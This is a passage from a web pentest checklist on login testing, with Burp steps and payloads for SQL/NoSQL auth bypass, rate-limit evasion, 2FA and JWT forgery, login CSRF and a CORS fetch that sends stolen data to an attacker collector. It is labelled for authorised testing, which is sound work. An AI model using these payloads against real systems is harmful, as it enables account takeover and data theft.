<!-- status: done -->
## WEB-FXN-02 · Login {#web-fxn-02}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-IAM-01](#web-iam-01) · **🔧 Payload bank** [→24](#web-hunt-24) · [→31](#web-hunt-31) · [→01](#web-hunt-01) · [→40](#web-hunt-40) · [→38](#web-hunt-38) · **Checks** 18 (8×P1, 7×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Identity · the primary auth gate — comprehensive, step-by-step. Benign proof only. Tooling: Burp (Proxy/Repeater/Intruder/Turbo Intruder + Comparer + Sequencer), two test accounts, your own collector.

### Checks (priority order)

#### 🔴 **P1** Auth-bypass via response / flag tampering
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a JS client decides "logged in" from a response field/token rather than a server-set cookie it can't see.

1. In Burp, enable Proxy → "Intercept responses" (or a match/replace rule) for the login request.
2. Log in with WRONG credentials and intercept the response.
3. Flip the tell the client reads, then forward and watch the UI proceed.
4. Alternatively, log in to YOUR account, capture the success body, and replay it for the failed login changing only the token/id.
5. Decisive step: make the next authed call (GET /api/me) — it must return victim/elevated data, or it's not a finding.

~~~~text
PAYLOAD (response edits): "success":false → true · "authenticated":false → true · "role":"user" → "admin" · status 401/403 → 200 · 302 → 200 (drop Location, keep the body)
~~~~

**Confirm:** a subsequent server request succeeds after the flip.  
**Escalate:** full auth bypass / admin.  Client-only flips the server ignores aren't findings.

#### 🔴 **P1** SQLi / NoSQLi auth bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** username/password reach a string-built query. Tell: a ' errors or changes behaviour.

1. In Repeater, put a classic bypass in the username and anything in the password; watch for login as the first row.
2. No luck? Add a time oracle to detect blind injection by delay.
3. For JSON logins, swap string values for NoSQL operator objects.
4. Confirm blind cases with a repeatable ~5s delay (send twice, compare timing).

~~~~text
PAYLOAD (SQL): ' OR '1'='1'-- - · admin'-- - · ' OR SLEEP(5)-- -
PAYLOAD (NoSQL JSON): {"user":"admin","pass":{"$ne":null}} · {"user":{"$gt":""},"pass":{"$gt":""}}
~~~~

**Confirm:** auth bypass, a DB error, or a repeatable delay tied to the payload.  
**Escalate:** data extraction / full auth bypass (prove benignly, stop).

#### 🔴 **P1** Credential brute / stuffing (limit bypass)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** throttling is weak or bypassable.

1. Send login to Intruder; fire ~50 wrong attempts on one account and note when 429/CAPTCHA/lock appears.
2. If IP-keyed, add a rotating X-Forwarded-For per request; if account-keyed, switch to password-spraying (one password across many users) to dodge per-account limits.
3. Try Turbo Intruder single-packet to beat a slow counter.
4. Prove only enough to show the control fails — don't actually crack real accounts.

~~~~text
PAYLOAD: header X-Forwarded-For: <random> · Turbo Intruder single-packet · spray Winter2026! across a user list
~~~~

**Confirm:** high-volume attempts pass the control (or a seeded test cred cracks).  
**Escalate:** ATO; org-wide credential stuffing.

#### 🔴 **P1** Pre-2FA / partial-session reuse
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** login is two-step — password issues a token, then 2FA.

1. Complete only the password step; in Burp, capture the token/cookie issued there.
2. Take an authed request that normally needs the post-2FA session and substitute the pre-2FA token.
3. Replay it against several authed endpoints (/api/me, settings, data).

~~~~text
PAYLOAD: place the pre-2FA Authorization/cookie where the post-2FA one belongs
~~~~

**Confirm:** the pre-2FA token authenticates a protected endpoint.  
**Escalate:** 2FA bypass → ATO.

#### 🟠 **P2** OAuth / SSO path skips local controls
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an alternate social/SSO login exists alongside password+2FA.

1. On an account that has a password AND 2FA, log in via "Sign in with Google/…".
2. Observe whether the SSO path reaches an authed session without prompting for 2FA or email verification.
3. Note link/unlink flows for the takeover chains on the OAuth page.

~~~~text
PAYLOAD: "Sign in with …" on a 2FA-protected account
~~~~

**Confirm:** the SSO path reaches authed state bypassing 2FA/verify.  
**Escalate:** ATO.

#### 🟠 **P2** Username / email enumeration
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a wrong-user response differs from a wrong-password one.

1. Log in with a known-registered email + wrong password, and an unregistered email + any password.
2. Send both to Comparer; diff message text, status, and especially timing (valid users hit the password hasher, so they're often slower).
3. If it leaks, confirm with a tiny authorized wordlist in Intruder (sort by response length/time).

~~~~text
PAYLOAD: known@x.com + badpass vs nobody@x.com + anypass
~~~~

**Confirm:** valid vs invalid users are distinguishable.  
**Escalate:** user list → targeted stuffing/reset.

#### 🟠 **P2** CAPTCHA / lockout bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a CAPTCHA or account-lockout gates repeated login.

1. Drop the captcha param, send it empty, then reuse one solved token across requests (tests single-use).
2. Determine lockout keying: does it lock the account (any IP) or the IP (any account)? Rotate the other field.
3. Check whether a successful or reset action clears the counter early.

~~~~text
PAYLOAD: drop g-recaptcha-response · reuse one solved token · rotate X-Forwarded-For / account
~~~~

**Confirm:** guessing continues past the control.  
**Escalate:** enables brute/stuffing; or account-lock DoS (see chain).

#### 🟠 **P2** Session fixation / cookie not rotated
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a session id is set before login.

1. Before logging in, note the session cookie value.
2. Log in; compare the cookie — did the server issue a NEW id?
3. If not, fixate: plant a known id in a victim's browser, have them log in, then reuse that id from your side.

~~~~text
PAYLOAD: set SESSIONID=known pre-login → still valid, same value, post-login?
~~~~

**Confirm:** a pre-auth session id stays valid after authentication.  
**Escalate:** fixation → session hijack.

#### 🟡 **P3** Password field handling (length / null / case / unicode)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the login comparison may normalize or truncate.

1. Log in with the correct password plus 1000 trailing chars (truncation).
2. Insert a null byte mid-password; try a case or unicode-normalized variant.
3. Any variant that authenticates proves a weak comparison / truncation bug.

~~~~text
PAYLOAD: <correct>+<1000 A's> · <correct>%00x · case/unicode variant of the real password
~~~~

**Confirm:** a malformed/variant password authenticates.  
**Escalate:** weak comparison shrinks brute space.

#### 🟡 **P3** Login CSRF
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the login POST has no anti-CSRF (or it isn't validated).

1. Confirm login works with the token removed.
2. Burp → Generate CSRF PoC with YOUR credentials as the hidden fields.
3. Load it in a victim browser; they're silently logged into your account; their later activity accrues to you.

~~~~text
PAYLOAD: <form action=/login method=POST> attacker creds, auto-submit
~~~~

**Confirm:** the victim is silently logged into the attacker's account.  
**Escalate:** login-CSRF → data capture / linking.

#### 🟠 **P2** Default / weak / reused credentials
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a login that might ship with defaults or seeded demo accounts.

1. Try ONE documented default pair for the product.
2. Check for seeded demo/test accounts; test known-breach creds only against your own test user.
3. No brute — single documented attempts only.

~~~~text
PAYLOAD: admin/admin · test/test · demo/demo (product-documented pair)
~~~~

**Confirm:** a default/weak credential logs in.  
**Escalate:** direct access.  Single documented pairs only.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop.

#### 🔴 **P1** SQLi authentication bypass on the login query · H1 #1069335 class
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the username/password hits a string-built SQL query.

1. In Repeater, put an auth-bypass payload in the username and anything in the password.
2. Watch for login as the first/admin row; if nothing, test a boolean then a time oracle.
3. Confirm blind by a repeatable delay; do not dump data.

~~~~text
PAYLOAD: ' OR 1=1-- - · admin'-- - · ' OR SLEEP(5)-- - · NoSQL {"username":{"$gt":""},"password":{"$gt":""}}
~~~~

**Confirm:** you authenticate without valid credentials.  
**Impact:** full auth bypass / data extraction.

#### 🔴 **P1** Login CSRF (token not verified) → forced login → victim data capture · H1 #834366 (HackerOne, $500)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the login CSRF token is present but not validated server-side.

1. In Repeater, drop/forge the authenticity_token and confirm login still succeeds.
2. Burp → Generate CSRF PoC posting YOUR credentials to /login.
3. Load it in a logged-out victim browser; they're now in your account; their saved cards/searches/uploads accrue to you.
4. Later log into your own account and read what they entered.

**Confirm:** a cross-site request logs the browser in with no valid token.  
**Impact:** login CSRF → data capture / account-linking seed.

#### 🔴 **P1** No rate-limit / lockout → credential brute AND account-lock DoS · H1 #1023635 (Mail.ru) · #1582778 (Reddit, critical)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the login/verify endpoint has weak or bypassable throttling.

1. Baseline ~100 attempts in Intruder; watch for 429/CAPTCHA/lock.
2. If IP-keyed, rotate X-Forwarded-For / X-Real-IP; if account-keyed, spread across accounts.
3. Test the inverse: if N failures lock an account, show you can lock any target user on demand with no interaction (DoS).

~~~~text
PAYLOAD: Turbo Intruder password list · X-Forwarded-For: <rand> per request
~~~~

**Confirm:** brute proceeds unthrottled, or a target account is lockable on demand.  
**Impact:** credential stuffing / targeted lockout DoS.

#### 🔴 **P1** Response manipulation on login → auth / 2FA-gate bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the client trusts the login response to decide "logged in" or "2FA required".

1. Submit wrong creds; intercept the response in Burp.
2. Flip the tell, then forward.
3. Make the next authed API call — it must return victim data, not just advance the UI.

~~~~text
PAYLOAD: "success":false→true · "twoFactorRequired":true→false · 401/403 → 200
~~~~

**Confirm:** a subsequent server request is authenticated.  
**Impact:** client-trust auth bypass.  Client-only flips the server ignores are not findings.

#### 🟠 **P2** JWT weaknesses in the session token issued at login
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** login returns a JWT the server then trusts.

1. Paste the JWT into Burp's JWT editor / jwt.io; read the header alg.
2. Try alg:none (strip the signature) and flip sub/role; send and see if accepted.
3. For HS256, run hashcat against the token with a wordlist; if the secret cracks, re-sign with your changed claims.
4. Test kid path-traversal/SQLi and jku/jwk header injection pointing at a key you host.

~~~~text
PAYLOAD: header {"alg":"none"} · {"alg":"HS256","kid":"../../dev/null"} · self-hosted jwk
~~~~

**Confirm:** a forged/modified token is accepted (flip sub/role → elevated response).  
**Impact:** token forgery → ATO / privesc.

#### 🟠 **P2** CORS misconfig on a post-login endpoint → cross-origin token/data theft · H1 #768151 (DoD)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an authed endpoint reflects Origin and sets Access-Control-Allow-Credentials: true.

1. In Repeater, add Origin: https://evil.com to a sensitive authed request; check if it's reflected in Access-Control-Allow-Origin with credentials allowed.
2. Host a page that does fetch('https://target/api/me',{credentials:'include'}).then(r=>r.text()).then(t=>navigator.sendBeacon('//YOUR-COLLECTOR',t)).
3. Open it in a logged-in browser and read the exfiltrated body at your collector.

**Confirm:** your origin reads authenticated response data.  
**Impact:** session/token/PII theft cross-origin.
